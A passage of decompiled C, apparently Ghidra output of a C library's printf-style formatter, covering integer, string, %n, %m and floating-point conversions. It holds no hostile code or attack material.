    pppppppbVar33 = local_290;
    pbVar31 = (byte *)0x0;
    pppppppbVar8 = local_290;
    do {
      if (*pppppppbVar8 == (byte ******)0x0) break;
      uVar16 = FUN_00060f38(auStack_2b4);
      if ((int)uVar16 < 0) {
        return (byte ******)0xffffffff;
      }
      if ((uint)((int)local_2f0 - (int)pbVar31) < uVar16) break;
      pbVar31 = pbVar31 + uVar16;
      pppppppbVar8 = pppppppbVar8 + 1;
    } while (pbVar31 < local_2f0);
    puVar32 = local_2b8;
    uVar18 = 0x4b;
    if ((int)pbVar31 < 0) goto LAB_00060acc;
    local_320 = local_2f4;
    FUN_00060cbc(local_2b8,0x20,local_2f8,pbVar31);
    if (pbVar31 == (byte *)0x0) {
      pbVar31 = (byte *)0x0;
    }
    else {
      pbVar30 = (byte *)0x0;
      do {
        puVar32 = local_2b8;
        if (*pppppppbVar33 == (byte ******)0x0) break;
        iVar11 = FUN_00060f38(auStack_2b4);
        pbVar30 = pbVar30 + iVar11;
        puVar32 = local_2b8;
        if (pbVar31 < pbVar30) break;
        if ((*local_2b8 & 0x20) == 0) {
          FUN_00061048(auStack_2b4,iVar11,local_2b8);
        }
        pppppppbVar33 = pppppppbVar33 + 1;
        puVar32 = local_2b8;
      } while (pbVar30 < pbVar31);
    }
LAB_00060264:
    pbVar30 = local_2f8;
    local_320 = local_2f4 ^ 0x2000;
    FUN_00060cbc(puVar32,0x20,local_2f8,pbVar31);
    if ((int)pbVar31 < (int)pbVar30) {
      pbVar31 = pbVar30;
    }
    goto switchD_0005f65c_caseD_5;
  }
  switch(pbVar19) {
  case (byte *)0x53:
    if (local_2f0 == (byte *)0x0) {
      pbVar31 = (byte *)0x0;
      local_320 = uVar20;
      FUN_00060cbc(local_2b8,0x20,local_2f8,0);
      goto LAB_00060264;
    }
    goto LAB_0005f724;
  default:
switchD_0005f2c4_caseD_54:
    uVar34 = 0;
    local_300 = (uint *)&DAT_00012418;
    pbVar19 = local_2f0;
    break;
  case (byte *)0x58:
  case (byte *)0x78:
    goto switchD_0005f2c4_caseD_58;
  case (byte *)0x61:
  case (byte *)0x65:
  case (byte *)0x66:
  case (byte *)0x67:
switchD_0005f2c4_caseD_61:
    if (((uint)puVar28 & (uint)((int)local_2f0 < 0)) != 0) goto LAB_00060ac8;
    in_q6._0_8_ = dVar36;
    dVar36 = (double)CONCAT44(uStack_28c,local_290);
    local_264 = 0;
    if (uStack_28c == 0xffffffff || (int)(uStack_28c + 1) < 0 != SCARRY4(uStack_28c,1)) {
      dVar36 = -dVar36;
      uVar34 = 1;
      puVar28 = (uint *)0x0;
      local_30c = "-0X+0X 0X-0x+0x 0x";
      dVar37 = dVar36;
    }
    else if ((uVar20 & 0x800) == 0) {
      local_30c = " 0X-0x+0x 0x";
      uVar34 = uVar20 & 1;
      if (uVar34 == 0) {
        local_30c = "0X+0X 0X-0x+0x 0x";
      }
      puVar28 = (uint *)(uVar34 ^ 1);
      dVar37 = (double)CONCAT44(uStack_28c,uVar20);
    }
    else {
      local_30c = "+0X 0X-0x+0x 0x";
      uVar34 = 1;
      puVar28 = (uint *)0x0;
      dVar37 = (double)((ulonglong)uStack_28c << 0x20);
    }
    local_308 = pbVar19;
    if ((~(uint)((ulonglong)dVar37 >> 0x20) & 0x7ff00000) == 0) {
      pbVar30 = (byte *)(uVar34 + 3);
      local_320 = uVar16;
      FUN_00060cbc(local_2b8,0x20,local_2f8,pbVar30);
      bVar35 = ((uint)local_308 & 0x20) == 0;
      puVar13 = &UNK_000134ab;
      if (bVar35) {
        puVar13 = &DAT_0001411c;
      }
      puVar29 = &UNK_000138d2;
      if (bVar35) {
        puVar29 = &UNK_000141f3;
      }
      uVar16 = *puVar32;
      if (NAN(dVar36)) {
        puVar29 = puVar13;
      }
      if ((uVar16 & 0x20) == 0) {
        FUN_00061048(local_30c,uVar34,puVar32);
        uVar16 = *puVar32;
      }
      if ((uVar16 & 0x20) == 0) {
        FUN_00061048(puVar29,3,puVar32);
      }
      local_320 = local_2f4 ^ 0x2000;
      FUN_00060cbc(puVar32,0x20,pbVar31,pbVar30);
      if ((int)pbVar31 < (int)pbVar30) {
        pbVar31 = pbVar30;
      }
      dVar36 = in_q6._0_8_;
      goto switchD_0005f65c_caseD_5;
    }
    local_310 = uVar34;
    local_300 = puVar28;
    uVar18 = FUN_00061120(SUB84(dVar36,0),&local_264);
    in_q8._0_8_ = (double)CONCAT44(extraout_s1,uVar18) + (double)CONCAT44(extraout_s1,uVar18);
    in_q8._8_8_ = (double)uVar40;
    dVar36 = in_q6._0_8_;
    if (in_q8._0_8_ == 0.0) {
      local_304 = (uint)local_308 | 0x20;
      uVar16 = local_264;
      if (((uint)local_308 | 0x20) == 0x61) goto LAB_0005f618;
    }
    else {
      local_304 = (uint)local_308 | 0x20;
      uVar16 = local_264 - 1;
      if (((uint)local_308 | 0x20) == 0x61) {
LAB_0005f618:
        local_264 = uVar16;
        if (((uint)local_308 & 0x20) != 0) {
          local_30c = local_30c + 9;
        }
        if (local_2f0 < (byte *)0xc) {
          in_q8._8_8_ = 16.0;
          pbVar31 = local_2f0 + -0xc;
          do {
            in_q8._8_8_ = in_q8._8_8_ * 16.0;
            bVar35 = pbVar31 != (byte *)0xffffffff;
            pbVar31 = pbVar31 + 1;
          } while (bVar35);
          if (*local_30c == '-') {
            in_q8._0_8_ = -(in_q8._8_8_ + (-in_q8._0_8_ - in_q8._8_8_));
          }
          else {
            in_q8._0_8_ = (in_q8._0_8_ + in_q8._8_8_) - in_q8._8_8_;
          }
        }
        if (local_264 == 0) {
          local_27b = 0x30;
          pbVar31 = local_2e4;
        }
        else {
          uVar16 = local_264;
          pbVar30 = local_2e4;
          if ((int)local_264 < 0) {
            uVar16 = -local_264;
          }
          do {
            pbVar31 = pbVar30;
            bVar35 = 9 < uVar16;
            *pbVar31 = (char)(uVar16 / 10) * -10 + (char)uVar16 | 0x30;
            uVar16 = uVar16 / 10;
            pbVar30 = pbVar31 + -1;
            puVar32 = local_2b8;
          } while (bVar35);
        }
        bVar7 = 0x2b;
        local_2fc = (uint *)(local_310 | 2);
        pbVar30 = pbVar31 + -2;
        *pbVar30 = (char)local_308 + 0xf;
        if ((int)local_264 < 0) {
          bVar7 = 0x2d;
        }
        pbVar31[-1] = bVar7;
        pbVar31 = abStack_27a;
        do {
          dVar37 = in_q8._0_8_;
          iVar11 = (int)(longlong)dVar37;
          in_q8._8_8_ = (double)(longlong)iVar11;
          in_q8._0_8_ = (dVar37 - in_q8._8_8_) * 16.0;
          pbVar19 = pbVar31 + 1;
          *pbVar31 = "0123456789ABCDEF\n"[iVar11] | (byte)((uint)local_308 & 0x20);
          if (((int)pbVar19 - (int)abStack_27a == 1) &&
             ((((local_2f4 & 8) != 0 || (0 < (int)local_2f0)) || (in_q8._0_8_ != 0.0)))) {
            pbVar19 = pbVar31 + 2;
            pbVar31[1] = 0x2e;
          }
          pbVar31 = pbVar19;
        } while (in_q8._0_8_ != 0.0);
        iVar11 = (int)local_2e0 - (int)pbVar30;
        pbVar9 = (byte *)(iVar11 + (int)local_2fc);
        if ((int)local_2f0 <= 0x7ffffffd - (int)pbVar9) {
          pbVar19 = pbVar19 + -(int)abStack_27a;
          local_320 = local_2f4;
          pbVar31 = pbVar19;
          if ((int)(pbVar19 + -2) < (int)local_2f0) {
            pbVar31 = local_2f0 + 2;
          }
          if (local_2f0 == (byte *)0x0) {
            pbVar31 = pbVar19;
          }
          pbVar9 = pbVar31 + (int)pbVar9;
          FUN_00060cbc(puVar32,0x20,local_2f8,pbVar9);
          if ((*puVar32 & 0x20) == 0) {
            FUN_00061048(local_30c,local_2fc,puVar32);
          }
          local_320 = local_2f4 ^ 0x10000;
          FUN_00060cbc(puVar32,0x30,local_2f8,pbVar9);
          if ((*puVar32 & 0x20) == 0) {
            FUN_00061048(abStack_27a,pbVar19,puVar32);
          }
          local_320 = 0;
          FUN_00060cbc(puVar32,0x30,(int)pbVar31 - (int)pbVar19,0);
          pbVar31 = local_2f8;
          if ((*puVar32 & 0x20) == 0) {
            FUN_00061048(pbVar30,iVar11,puVar32);
            pbVar31 = local_2f8;
          }
          goto LAB_00060a64;
        }
        goto LAB_00060ac8;
      }
      in_q8._0_8_ = in_q8._0_8_ * dVar4;
      local_264 = local_264 - 0x1d;
    }
    if ((int)local_2f0 < 0) {
      local_2f0 = (byte *)0x6;
    }
    iVar11 = 0x120;
    if ((int)local_264 < 0) {
      iVar11 = 0;
    }
    local_2fc = (uint *)((int)local_260 + iVar11);
    puVar28 = (uint *)((int)local_260 + iVar11);
    do {
      dVar37 = in_q8._0_8_;
      uVar16 = (uint)(0.0 < dVar37) * (int)(longlong)dVar37;
      in_q8._8_8_ = (double)uVar16;
      in_q8._0_8_ = (dVar37 - in_q8._8_8_) * dVar5;
      puVar14 = puVar28 + 1;
      *puVar28 = uVar16;
      puVar28 = puVar14;
    } while (in_q8._0_8_ != 0.0);
    local_314 = local_264;
    puVar28 = local_2fc;
    if ((int)local_264 < 1) {
      in_q6 = SIMDExpandImmediate(0,0,10);
    }
    else {
      in_q6 = SIMDExpandImmediate(0,0,10);
      do {
        uVar16 = local_264;
        if (0x1c < (int)local_264) {
          uVar16 = 0x1d;
        }
        puVar26 = puVar14;
        if (puVar28 <= puVar14 + -1) {
          uVar34 = 0;
          puVar32 = (uint *)0xc4653600;
          puVar14 = puVar14 + -1;
          do {
            uVar22 = *puVar14;
            uVar21 = uVar16 - 0x20;
            uVar20 = uVar22 >> (0x20 - uVar16 & 0xff);
            if (-1 < (int)uVar21) {
              uVar20 = uVar22 << (uVar21 & 0xff);
            }
            uVar22 = uVar22 << (uVar16 & 0xff);
            if (-1 < (int)uVar21) {
              uVar22 = 0;
            }
            iVar11 = uVar22 + uVar34;
            uVar34 = FUN_00037550(iVar11,uVar20 + CARRY4(uVar22,uVar34),1000000000,0);
            puVar10 = puVar14 + -1;
            *puVar14 = uVar34 * -1000000000 + iVar11;
            puVar14 = puVar10;
          } while (puVar28 <= puVar10);
          if (uVar34 != 0) {
            puVar28 = puVar28 + -1;
            *puVar28 = uVar34;
          }
        }
        do {
          puVar14 = puVar26;
          if (puVar14 <= puVar28) break;
          puVar26 = puVar14 + -1;
        } while (puVar14[-1] == 0);
        local_264 = local_264 - uVar16;
      } while (0 < (int)local_264);
    }
    puVar26 = local_2b8;
    if (local_264 == 0xffffffff || (int)(local_264 + 1) < 0 != SCARRY4(local_264,1)) {
      iVar11 = (uint)(local_2f0 + 0x19) / 9 + 1;
      puVar10 = puVar14;
      do {
        uVar16 = -local_264;
        if (8 < (int)uVar16) {
          uVar16 = 9;
        }
        puVar14 = puVar10;
        if (puVar28 < puVar10) {
          uVar20 = 0;
          puVar23 = puVar28;
          do {
            uVar34 = *puVar23;
            puVar24 = puVar23 + 1;
            *puVar23 = uVar20 + (uVar34 >> (uVar16 & 0xff));
            uVar20 = (uVar34 & ~(-1 << (uVar16 & 0xff))) * (local_2d8 >> (uVar16 & 0xff));
            puVar23 = puVar24;
          } while (puVar24 < puVar10);
          uVar34 = *puVar28;
          if (uVar20 != 0) {
            puVar14 = puVar10 + 1;
            *puVar10 = uVar20;
          }
        }
        else {
          uVar34 = *puVar28;
        }
        local_264 = local_264 + uVar16;
        puVar28 = puVar28 + (uVar34 == 0);
        puVar10 = puVar28;
        if (local_304 == 0x66) {
          puVar10 = local_2fc;
        }
        if (iVar11 < (int)puVar14 - (int)puVar10 >> 2) {
          puVar14 = puVar10 + iVar11;
        }
        puVar10 = puVar14;
      } while ((int)local_264 < 0);
    }
    uVar16 = 0;
    if (puVar28 < puVar14) {
      uVar16 = ((int)local_2fc - (int)puVar28 >> 2) * 9;
      if (9 < *puVar28) {
        iVar11 = 10;
        do {
          uVar16 = uVar16 + 1;
          uVar34 = iVar11 * 10;
          iVar11 = iVar11 * 10;
        } while (uVar34 <= *puVar28);
      }
    }
    pbVar31 = local_2f0;
    if (local_304 != 0x66) {
      pbVar31 = local_2f0 + -uVar16;
    }
    pbVar30 = local_2f0;
    if (local_2f0 != (byte *)0x0) {
      pbVar30 = (byte *)0x1;
    }
    iVar11 = (int)pbVar31 - ((uint)pbVar30 & (uint)(local_304 == 0x67));
    if (iVar11 < ((int)puVar14 - (int)local_2fc >> 2) + ((int)puVar14 - (int)local_2fc) * 2 + -9) {
      iVar11 = iVar11 + 0x2400;
      puVar32 = (uint *)0x49;
      uVar34 = 10;
      iVar15 = iVar11 / 9;
      iVar11 = iVar11 % 9;
      if ((int)local_314 < 0) {
        puVar32 = (uint *)0x1;
      }
      if (iVar11 < 8) {
        uVar20 = 7 - iVar11;
        uVar34 = 0xbU - iVar11 & 0xfffffffc;
        uVar22 = in_q9._0_4_ & 0xffff0000 | uVar20 & 0xffff;
        auVar39._8_8_ = DAT_0005ff68;
        auVar39._0_8_ = DAT_0005ff60;
        do {
          auVar38 = auVar39;
          uVar34 = uVar34 - 4;
          auVar39 = VectorMultiply(auVar38,in_q6,4);
        } while (uVar34 != 0);
        uVar40 = CONCAT44(uVar22,uVar22);
        auVar1._8_8_ = uVar40;
        auVar1._0_8_ = uVar40;
        auVar41._8_8_ = DAT_0005ff78;
        auVar41._0_8_ = DAT_0005ff70;
        uVar2 = CONCAT44(uVar20,uVar20) & 0xfffffffcfffffffc;
        auVar3._8_8_ = uVar2;
        auVar3._0_8_ = uVar2;
        in_q9 = VectorCompareGreaterThan(auVar3 | auVar41,auVar1,4);
        auVar39 = VectorBitwiseInsertIfTrue(auVar39,auVar38,in_q9);
        in_q8._8_8_ = auVar39._8_8_;
        in_q8._0_8_ = (double)VectorMultiply(auVar39._0_8_,in_q8._8_8_,4);
        uVar34 = SUB84(in_q8._0_8_,0) * (int)((ulonglong)in_q8._0_8_ >> 0x20);
      }
      puVar10 = auStack_1260 + (int)((int)puVar32 + iVar15);
      uVar22 = *puVar10;
      uVar20 = uVar22 / uVar34;
      uVar21 = uVar20 * uVar34;
      if (uVar22 != uVar21 || auStack_1260 + (int)((int)puVar32 + iVar15 + 1) != puVar14) {
        in_q9._0_8_ = DAT_0005ff80;
        if (((uVar20 & 1) != 0) ||
           (((dVar37 = dVar6, uVar34 == local_2d8 && (puVar28 < puVar10)) &&
            ((abStack_1264[iVar15 * 4 + (int)puVar32 * 4] & 1) != 0)))) {
          dVar37 = DAT_0005ff80;
        }
        uVar22 = uVar22 - uVar20 * uVar34;
        in_q8._8_8_ = 1.5;
        if (uVar22 == uVar34 >> 1 && auStack_1260 + (int)((int)puVar32 + iVar15 + 1) == puVar14) {
          in_q8._8_8_ = 1.0;
        }
        if (uVar22 < uVar34 >> 1) {
          in_q8._8_8_ = dVar36;
        }
        if ((local_300 == (uint *)0x0) && (*local_30c == '-')) {
          in_q8._8_8_ = -in_q8._8_8_;
          dVar37 = -dVar37;
        }
        in_q8._8_8_ = dVar37 + in_q8._8_8_;
        in_q8._0_8_ = dVar37;
        *puVar10 = uVar21;
        if (in_q8._8_8_ != dVar37) {
          *puVar10 = uVar21 + uVar34;
          if (999999999 < uVar21 + uVar34) {
            puVar23 = (uint *)(local_2ec + (int)puVar32 * 4 + iVar15 * 4);
            do {
              puVar10 = puVar23;
              puVar10[1] = 0;
              if (puVar10 < puVar28) {
                puVar28 = puVar28 + -1;
                *puVar28 = 0;
              }
              uVar16 = *puVar10;
              *puVar10 = uVar16 + 1;
              puVar23 = puVar10 + -1;
            } while (999999999 < uVar16 + 1);
          }
          uVar16 = ((int)local_2fc - (int)puVar28 >> 2) * 9;
          if (9 < *puVar28) {
            iVar11 = 10;
            do {
              uVar16 = uVar16 + 1;
              uVar34 = iVar11 * 10;
              iVar11 = iVar11 * 10;
            } while (uVar34 <= *puVar28);
          }
        }
      }
      if (puVar10 + 1 < puVar14) {
        puVar14 = puVar10 + 1;
      }
    }
    do {
      local_300 = puVar14;
      uVar34 = local_310;
      if (local_300 <= puVar28) break;
      puVar14 = local_300 + -1;
    } while (local_300[-1] == 0);
    if (local_304 == 0x67) {
      if (local_2f0 == (byte *)0x0) {
        local_2f0 = (byte *)0x1;
      }
      uVar20 = 0xffffffff;
      iVar11 = -2;
      if ((int)uVar16 < (int)local_2f0 &&
          (uVar16 != 0xfffffffb && (int)(uVar16 + 5) < 0 == SCARRY4(uVar16,5))) {
        uVar20 = ~uVar16;
        iVar11 = -1;
      }
      pbVar31 = local_2f0 + uVar20;
      local_308 = local_308 + iVar11;
      local_304 = local_2f4 & 8;
      local_2f0 = pbVar31;
      if (local_304 == 0) {
        uVar20 = 0xfffffff7;
        if (((puVar28 < local_300) && (uVar22 = local_300[-1], uVar22 != 0)) &&
           (uVar20 = 0, (uVar22 * -0x33333333 >> 1 | uVar22 * -0x80000000) < 0x1999999a)) {
          uVar21 = 10;
          uVar20 = 0xffffffff;
          do {
            uVar20 = uVar20 + 1;
            uVar21 = uVar21 * 10;
          } while (uVar22 == (uVar22 / uVar21) * uVar21);
          uVar20 = ~uVar20;
          puVar26 = local_2b8;
        }
        iVar11 = ((int)local_300 - (int)local_2fc >> 2) * 9;
        if (((uint)local_308 & 0xffffffdf) != 0x46) {
          iVar11 = uVar16 + iVar11;
        }
        local_304 = 0;
        uVar20 = (iVar11 + uVar20) - 9;
        local_2f0 = (byte *)(uVar20 & ~((int)uVar20 >> 0x1f));
        if ((int)pbVar31 < (int)local_2f0) {
          local_2f0 = pbVar31;
        }
      }
    }
    else {
      local_304 = local_2f4 & 8;
    }
    uVar20 = (uint)local_2f0 | local_304;
    iVar11 = 0x7ffffffe;
    if (uVar20 != 0) {
      iVar11 = 0x7ffffffd;
    }
    if ((int)local_2f0 <= iVar11) {
      pbVar31 = local_2f0;
      if (uVar20 != 0) {
        pbVar31 = local_2f0 + 1;
      }
      pbVar31 = pbVar31 + 1;
      uVar22 = (uint)local_308 & 0xffffffdf;
      if (uVar22 == 0x46) {
        if ((int)((uint)pbVar31 ^ 0x7fffffff) < (int)uVar16) goto LAB_00060ac8;
        uVar16 = uVar16 & ~((int)uVar16 >> 0x1f);
      }
      else {
        pbVar30 = local_2e0;
        if (uVar16 != 0) {
          uVar21 = uVar16;
          pbVar19 = local_2e4;
          if ((int)uVar16 < 0) {
            uVar21 = -uVar16;
          }
          do {
            pbVar30 = pbVar19;
            *pbVar30 = (char)(uVar21 / 10) * -10 + (char)uVar21 | 0x30;
            bVar35 = 9 < uVar21;
            uVar21 = uVar21 / 10;
            puVar26 = local_2b8;
            pbVar19 = pbVar30 + -1;
            local_314 = uVar22;
            local_310 = uVar20;
          } while (bVar35);
        }
        if ((int)local_2e0 - (int)pbVar30 < 2) {
          iVar11 = (int)local_2e0 - (int)pbVar30;
          do {
            iVar11 = iVar11 + 1;
            pbVar30 = pbVar30 + -1;
            *pbVar30 = 0x30;
          } while (iVar11 < 2);
        }
        bVar7 = 0x2b;
        puVar32 = (uint *)(pbVar30 + -2);
        *(byte *)puVar32 = (byte)local_308;
        if ((int)uVar16 < 0) {
          bVar7 = 0x2d;
        }
        pbVar30[-1] = bVar7;
        uVar16 = (int)local_2e0 - (int)puVar32;
        if ((int)((uint)pbVar31 ^ 0x7fffffff) < (int)uVar16) goto LAB_00060ac8;
      }
      if ((int)(pbVar31 + uVar16) <= (int)(uVar34 ^ 0x7fffffff)) {
        local_308 = pbVar31 + uVar16 + uVar34;
        local_320 = local_2f4;
        FUN_00060cbc(puVar26,0x20,local_2f8);
        if ((*puVar26 & 0x20) == 0) {
          FUN_00061048(local_30c,uVar34,puVar26);
        }
        local_320 = local_2f4 ^ 0x10000;
        FUN_00060cbc(puVar26,0x30,local_2f8,local_308);
        pbVar30 = local_2d0;
        if (uVar22 == 0x46) {
          local_310 = uVar20;
          puVar32 = puVar28;
          if (local_2fc < puVar28) {
            puVar28 = local_2fc;
            puVar32 = local_2fc;
          }
          do {
            if (*puVar28 == 0) {
              pbVar31 = pbVar30;
              if (puVar28 == puVar32) {
LAB_0006072c:
                local_272 = 0x30;
                pbVar31 = local_2c8;
              }
              else {
LAB_00060714:
                do {
                  pbVar31 = pbVar31 + -1;
                  *pbVar31 = 0x30;
                } while (abStack_27a < pbVar31);
              }
            }
            else {
              uVar16 = *puVar28;
              iVar11 = 8;
              do {
                iVar15 = iVar11;
                abStack_27a[iVar15] = (char)(uVar16 / 10) * -10 + (char)uVar16 | 0x30;
                bVar35 = 9 < uVar16;
                uVar16 = uVar16 / 10;
                iVar11 = iVar15 + -1;
              } while (bVar35);
              pbVar31 = abStack_27a + iVar15;
              if (puVar28 == puVar32) {
                if (iVar15 == 9) goto LAB_0006072c;
              }
              else if (1 < iVar15 + 1) goto LAB_00060714;
            }
            if ((*local_2b8 & 0x20) == 0) {
              FUN_00061048(pbVar31,(int)pbVar30 - (int)pbVar31,local_2b8);
            }
            puVar28 = puVar28 + 1;
          } while (puVar28 <= local_2fc);
          if ((local_310 != 0) && ((*local_2b8 & 0x20) == 0)) {
            FUN_00061048(&DAT_00014e92,1,local_2b8);
          }
          pbVar31 = local_2f8;
          pbVar19 = local_2f0;
          if ((0 < (int)local_2f0) && (puVar28 < local_300)) {
            do {
              uVar16 = *puVar28;
              pbVar19 = local_2c8;
              pbVar9 = pbVar30;
              if (uVar16 == 0) goto LAB_00060810;
              do {
                pbVar30 = pbVar19;
                *pbVar30 = (char)(uVar16 / 10) * -10 + (char)uVar16 | 0x30;
                bVar35 = 9 < uVar16;
                uVar16 = uVar16 / 10;
                pbVar19 = pbVar30 + -1;
                pbVar9 = local_2d0;
              } while (bVar35);
              while (abStack_27a < pbVar30) {
LAB_00060810:
                pbVar30 = pbVar30 + -1;
                *pbVar30 = 0x30;
              }
              if ((*local_2b8 & 0x20) == 0) {
                pbVar19 = (byte *)0x9;
                if ((int)local_2f0 < 9) {
                  pbVar19 = local_2f0;
                }
                FUN_00061048(pbVar30,pbVar19,local_2b8);
              }
              puVar28 = puVar28 + 1;
              pbVar19 = local_2f0 + -9;
            } while ((puVar28 < local_300) &&
                    (bVar35 = 9 < (int)local_2f0, pbVar30 = pbVar9, local_2f0 = pbVar19, bVar35));
          }
          puVar32 = local_2b8;
          local_320 = 0;
          FUN_00060cbc(local_2b8,0x30,pbVar19 + 9,9);
          pbVar9 = local_308;
        }
        else {
          puVar14 = local_300;
          if (local_300 <= puVar28) {
            puVar14 = puVar28 + 1;
          }
          puVar26 = puVar28;
          local_2fc = puVar32;
          if (-1 < (int)local_2f0) {
            do {
              local_300 = puVar14;
              uVar16 = *puVar26;
              pbVar31 = local_2c8;
              if (uVar16 == 0) {
                local_272 = 0x30;
                pbVar30 = local_2c8;
              }
              else {
                do {
                  pbVar30 = pbVar31;
                  bVar35 = 9 < uVar16;
                  *pbVar30 = (char)(uVar16 / 10) * -10 + (char)uVar16 | 0x30;
                  uVar16 = uVar16 / 10;
                  pbVar31 = pbVar30 + -1;
                } while (bVar35);
              }
              if (puVar26 == puVar28) {
                if ((*local_2b8 & 0x20) == 0) {
                  FUN_00061048(pbVar30,1);
                }
                pbVar30 = pbVar30 + 1;
                if (((local_304 != 0) || (0 < (int)local_2f0)) && ((*local_2b8 & 0x20) == 0)) {
                  FUN_00061048(&DAT_00014e92,1);
                }
              }
              else {
                while (abStack_27a < pbVar30) {
                  pbVar30 = pbVar30 + -1;
                  *pbVar30 = 0x30;
                }
              }
              pbVar31 = local_2d0 + -(int)pbVar30;
              if ((*local_2b8 & 0x20) == 0) {
                pbVar19 = local_2f0;
                if ((int)pbVar31 < (int)local_2f0) {
                  pbVar19 = pbVar31;
                }
                FUN_00061048(pbVar30,pbVar19,local_2b8);
              }
              local_2f0 = local_2f0 + -(int)pbVar31;
            } while ((puVar26 + 1 < local_300) &&
                    (puVar26 = puVar26 + 1, puVar14 = local_300,
                    local_2f0 != (byte *)0xffffffff &&
                    (int)(local_2f0 + 1) < 0 == SCARRY4((int)local_2f0,1)));
          }
          puVar32 = local_2b8;
          local_320 = 0;
          FUN_00060cbc(local_2b8,0x30,local_2f0 + 0x12,0x12);
          pbVar9 = local_308;
          pbVar31 = local_2f8;
          if ((*puVar32 & 0x20) == 0) {
            FUN_00061048(local_2fc,(int)local_2e0 - (int)local_2fc,puVar32);
            pbVar9 = local_308;
            pbVar31 = local_2f8;
          }
        }
LAB_00060a64:
        local_320 = local_2f4 ^ 0x2000;
        FUN_00060cbc(puVar32,0x20,pbVar31,pbVar9);
        uVar18 = 0x4b;
        if ((int)pbVar31 < (int)pbVar9) {
          pbVar31 = pbVar9;
        }
        if ((int)pbVar31 < 0) goto LAB_00060acc;
        goto switchD_0005f65c_caseD_5;
      }
    }
    goto LAB_00060ac8;
  case (byte *)0x63:
    local_291 = SUB41(local_290,0);
LAB_00060144:
    uVar34 = 0;
    local_300 = (uint *)&DAT_00012418;
    pbVar19 = (byte *)0x1;
    pppppppbVar33 = local_2dc;
    local_2f4 = uVar16;
    break;
  case (byte *)0x64:
  case (byte *)0x69:
    if (uStack_28c == 0xffffffff || (int)(uStack_28c + 1) < 0 != SCARRY4(uStack_28c,1)) {
      bVar35 = local_290 != (byte *******)0x0;
      local_290 = (byte *******)-(int)local_290;
      uStack_28c = -(uStack_28c + bVar35);
      uVar34 = 1;
      goto LAB_0005f9c4;
    }
    if ((uVar20 & 0x800) == 0) {
      uVar34 = uVar20 & 1;
      local_300 = (uint *)&DAT_00012418;
      if (uVar34 != 0) {
        local_300 = (uint *)&DAT_0001241a;
      }
    }
    else {
      uVar34 = 1;
      local_300 = (uint *)&DAT_00012419;
    }
    goto LAB_0005fdec;
  case (byte *)0x6d:
    uVar34 = *(uint *)(local_2e8 + -0x5c);
    if (0x83 < uVar34) {
      uVar34 = 0;
    }
    pppppppbVar33 = (byte *******)("No error information" + (ushort)(&DAT_00026d62)[uVar34]);
    goto LAB_0005f900;
  case (byte *)0x6e:
    pbVar31 = (byte *)0x0;
    switch(uVar22) {
    case 0:
    case 1:
    case 6:
      *local_290 = local_2bc;
      break;
    case 2:
    case 7:
      *local_290 = local_2bc;
      pppppppbVar17[1] = (byte ******)((int)local_2bc >> 0x1f);
      break;
    case 3:
      *(short *)local_290 = (short)local_2bc;
      break;
    case 4:
      *(byte *)local_290 = (byte)local_2bc;
    }
    goto switchD_0005f65c_caseD_5;
  case (byte *)0x6f:
    pppppppbVar8 = local_290;
    uVar16 = uStack_28c;
    pppppppbVar17 = local_2dc;
    pppppppbVar33 = local_2d4;
    if (local_290 != (byte *******)0x0 || uStack_28c != 0) {
      do {
        pppppppbVar33 = pppppppbVar17;
        *(byte *)pppppppbVar33 = (byte)pppppppbVar8 & 7 | 0x30;
        pppppppbVar8 = (byte *******)((uint)pppppppbVar8 >> 3 | uVar16 << 0x1d);
        uVar34 = uVar16 >> 3;
        uVar16 = uVar16 >> 3;
        pppppppbVar17 = (byte *******)((int)pppppppbVar33 + -1);
      } while (pppppppbVar8 != (byte *******)0x0 || uVar34 != 0);
    }
    uVar34 = 0;
    local_300 = (uint *)&DAT_00012418;
    if (((uVar20 & 8) != 0) && ((int)local_2f0 <= (int)local_2d4 - (int)pppppppbVar33)) {
      pbVar30 = (byte *)(((int)local_2d4 - (int)pppppppbVar33) + 1);
    }
    goto LAB_0005fea0;
  case (byte *)0x70:
    pbVar19 = (byte *)0x78;
    if (local_2f0 < (byte *)0x9) {
      local_2f0 = (byte *)0x8;
    }
    local_2f4 = uVar20 | 8;
    goto switchD_0005f2c4_caseD_58;
  case (byte *)0x73:
    pppppppbVar33 = local_290;
    if (local_290 == (byte *******)0x0) {
      pppppppbVar33 = (byte *******)"(null)";
    }
LAB_0005f900:
    pbVar19 = (byte *)0x7fffffff;
    if (local_2f0 < (byte *)0x7fffffff) {
      pbVar19 = local_2f0;
    }
    iVar11 = FUN_0006166c(pppppppbVar33,pbVar19);
    if (iVar11 != 0) {
      pbVar19 = (byte *)(iVar11 - (int)pppppppbVar33);
    }
    pppppppbVar8 = (byte *******)((int)pppppppbVar33 + (int)pbVar19);
    uVar34 = 0;
    local_300 = (uint *)&DAT_00012418;
    local_2f4 = uVar16;
    if ((pbVar30 == (byte *)0xffffffff || (int)(pbVar30 + 1) < 0 != SCARRY4((int)pbVar30,1)) &&
       (*(byte *)pppppppbVar8 != 0)) goto LAB_00060ac8;
    break;
  case (byte *)0x75:
    uVar34 = 0;
LAB_0005f9c4:
    local_300 = (uint *)&DAT_00012418;
LAB_0005fdec:
    uVar2 = CONCAT44(uStack_28c,local_290);
    pppppppbVar8 = local_290;
    pppppppbVar17 = local_2dc;
    pppppppbVar33 = local_2d4;
    if (uStack_28c != 0) {
      do {
        local_304 = uVar34;
        pppppppbVar33 = pppppppbVar17;
        uVar42 = FUN_00037550((int)uVar2,(int)(uVar2 >> 0x20),10,0);
        pppppppbVar8 = (byte *******)uVar42;
        *(byte *)pppppppbVar33 = (char)uVar42 * -10 + (char)uVar2 | 0x30;
        bVar35 = 0x9ffffffff < uVar2;
        pppppppbVar17 = (byte *******)((int)pppppppbVar33 + -1);
        uVar34 = local_304;
        uVar2 = uVar42;
      } while (bVar35);
    }
    pbVar30 = local_2f0;
    if (pppppppbVar8 != (byte *******)0x0) {
      do {
        pppppppbVar33 = (byte *******)((int)pppppppbVar33 + -1);
        *(byte *)pppppppbVar33 =
             (char)(byte *******)((uint)pppppppbVar8 / 10) * -10 + (char)pppppppbVar8 | 0x30;
        bVar35 = (byte *******)0x9 < pppppppbVar8;
        pppppppbVar8 = (byte *******)((uint)pppppppbVar8 / 10);
      } while (bVar35);
    }
    goto LAB_0005fea0;
  }
  goto LAB_0006016c;
LAB_00060abc:
  *(uint *)(param_5 + uVar34 * 4) = uVar16;
  goto LAB_0005eda0;
switchD_0005f2c4_caseD_58:
  uVar34 = 0;
  local_300 = (uint *)&DAT_00012418;
  pbVar30 = local_2f0;
  pppppppbVar33 = local_2d4;
